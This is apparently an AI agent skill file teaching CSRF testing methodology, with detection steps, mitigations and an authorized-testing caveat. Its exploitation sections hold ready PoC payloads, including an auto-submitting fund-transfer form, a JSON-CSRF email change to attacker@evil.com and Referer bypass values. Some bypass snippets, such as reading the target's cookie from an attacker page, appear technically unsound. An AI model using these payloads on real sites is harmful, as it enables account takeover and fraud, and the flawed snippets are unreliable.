---
name: csrf-testing
description: Professional skills and methodology for CSRF Cross-Site Request Forgery testing
version: 1.0.0
---

# CSRF Cross-Site Request Forgery Testing

## Overview

CSRF (Cross-Site Request Forgery) is an attack that exploits a user's authenticated state to perform unauthorized actions. This skill provides methods for detecting, exploiting, and mitigating CSRF vulnerabilities.

## Vulnerability Principle

- Attacker induces the user to visit a malicious page
- The malicious page automatically sends requests to the target website
- The browser automatically includes the user's authentication information (Cookies, Session)
- The target website mistakenly treats this as a legitimate user action

## Testing Methods

### 1. Identify Sensitive Operations

- Password modification
- Email address modification
- Fund transfer operations
- Permission changes
- Data deletion
- Status updates

### 2. Detect CSRF Tokens

**Check for Token Protection:**
```html
<!-- Protected by Token -->
<form method="POST" action="/change-password">
  <input type="hidden" name="csrf_token" value="abc123">
  <input type="password" name="new_password">
</form>

<!-- No Token Protection - CSRF Risk Exists -->
<form method="POST" action="/change-email">
  <input type="email" name="new_email">
</form>
```

### 3. Validate Token Effectiveness

**Test if Tokens are Predictable:**
- Is the token based on a timestamp?
- Is the token based on user ID?
- Can the token be reused?
- Is the token shared across multiple requests?

### 4. Check Referer Validation

**Test if Referer Checks can be Bypassed:**
```javascript
// Normal Request
Referer: https://target.com/change-password

// Test Bypass
Referer: https://target.com.evil.com
Referer: https://evil.com/?target.com
Referer: (empty)
```

## Exploitation Techniques

### Basic CSRF Attack

**Automatic HTML Form Submission:**
```html
<form action="https://target.com/api/transfer" method="POST" id="csrf">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### JSON CSRF

**Bypass Content-Type Checks:**
```html
<!-- Submitting JSON via form -->
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

### GET Request CSRF

**Exploiting GET Requests:**
```html
<img src="https://target.com/api/delete?id=123">
```

## Bypass Techniques

### Token Bypass

**If Token is in Cookie:**
```javascript
// If Token exists in both Cookie and Form
// Attempt to submit only the Token from Cookie
fetch('https://target.com/api/action', {
  method: 'POST',
  credentials: 'include',
  body: 'action=delete&id=123'
  // Does not include csrf_token parameter, relies on Cookie
});
```

### SameSite Cookie Bypass

**Exploiting Subdomains:**
- If SameSite=Lax, GET requests can still carry Cookies
- Exploit attacks via subdomains

### Double Submit Cookie

**Bypassing Token Validation:**
```html
<!-- If Token is in Cookie and validation logic has flaws -->
<form action="https://target.com/api/action" method="POST">
  <input type="hidden" name="csrf_token" value="">
  <script>
    // Read Token from Cookie
    document.cookie.split(';').forEach(c => {
      if(c.trim().startsWith('csrf_token=')) {
        document.querySelector('input[name="csrf_token"]').value = 
          c.split('=')[1];
      }
    });
  </script>
</form>
```

## Tool Usage

### Burp Suite

**Using CSRF PoC Generator:**
1. Intercept target request
2. Right-click → Engagement tools → Generate CSRF PoC
3. Test the generated PoC

### OWASP ZAP

```bash
# Perform CSRF scan using ZAP
zap-cli quick-scan --self-contained --start-options '-config api.disablekey=true' http://target.com
```

## Verification and Reporting

### Verification Steps

1. Confirm target operation lacks CSRF Token protection
2. Construct malicious request and verify executability
3. Assess impact (data leakage, privilege escalation, financial loss, etc.)
4. Record complete Proof of Concept (PoC)

### Reporting Key Points

- Vulnerability location and affected operations
- Attack scenarios and scope of impact
- Complete exploitation steps and PoC
- Remediation suggestions (CSRF Tokens, SameSite Cookies, Referer validation, etc.)

## Mitigation Measures

### Recommended Solutions

1. **CSRF Token**
   - Each form includes a unique token
   - Token stored in Session
   - Validate token effectiveness

2. **SameSite Cookie**
   ```javascript
   Set-Cookie: session=abc123; SameSite=Strict; Secure
   ```

3. **Double Submit Cookie**
   - Token exists in both Cookie and form
   - Verify both match

4. **Referer Validation**
   - Validate Referer is from the same origin
   - Handle empty Referers appropriately

## Precautions

- Conduct testing only in authorized environments
- Avoid causing actual impact to user accounts
- Record all testing steps
- Consider behavioral differences across browsers
